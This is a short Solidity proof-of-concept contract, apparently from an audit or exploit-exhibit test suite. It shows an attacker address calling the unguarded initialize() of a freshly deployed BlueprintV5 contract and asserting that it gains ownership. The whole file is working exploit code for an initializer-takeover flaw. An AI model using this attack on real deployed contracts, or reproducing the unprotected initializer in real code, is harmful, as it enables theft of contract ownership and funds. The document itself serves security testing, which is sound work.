// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L15_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA77AC4);
        _attacker(attacker);

        // Closest realistic variant: a freshly deployed BlueprintV5 (as exists
        // between deployment and initialization) has no initializer guard
        // preventing an arbitrary caller from claiming ownership.
        BlueprintV5 fresh = new BlueprintV5();
        _protocol(address(fresh));

        bytes memory data = abi.encodeWithSignature("initialize()");
        bool ok = _bypass("initializeUnprotected", address(fresh), data);

        assertTrue(ok, "initialize did not succeed");
        assertEq(fresh.owner(), attacker, "attacker did not gain ownership");
    }
}

